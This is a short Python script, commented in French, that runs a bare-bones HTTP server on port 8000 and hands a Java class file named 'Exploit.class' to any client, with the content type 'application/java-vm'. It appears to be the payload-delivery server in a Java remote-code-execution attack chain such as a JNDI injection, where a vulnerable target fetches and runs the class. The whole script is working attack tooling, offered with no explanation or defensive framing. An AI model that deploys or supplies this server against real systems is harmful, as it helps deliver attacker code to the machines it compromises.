#!/usr/bin/env python3
import socket
import sys

HOST, PORT = "0.0.0.0", 8000
CLASSFILE = sys.argv[1] if len(sys.argv) > 1 else "Exploit.class"

with open(CLASSFILE, "rb") as f:
    DATA = f.read()

# Création du serveur TCP
srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind((HOST, PORT))
srv.listen(5)

print(f"[http] en ecoute sur {HOST}:{PORT}, sert {CLASSFILE} ({len(DATA)} octets)")

while True:
    conn, addr = srv.accept()

    first = conn.recv(4096).decode(errors="ignore").split("\r\n", 1)[0]
    print(f"[http] {addr[0]} -> {first}")

    head = (
        f"HTTP/1.1 200 OK\r\n"
        f"Content-Type: application/java-vm\r\n"
        f"Content-Length: {len(DATA)}\r\n"
        f"Connection: close\r\n\r\n"
    ).encode()

    conn.sendall(head + DATA)
    conn.close()
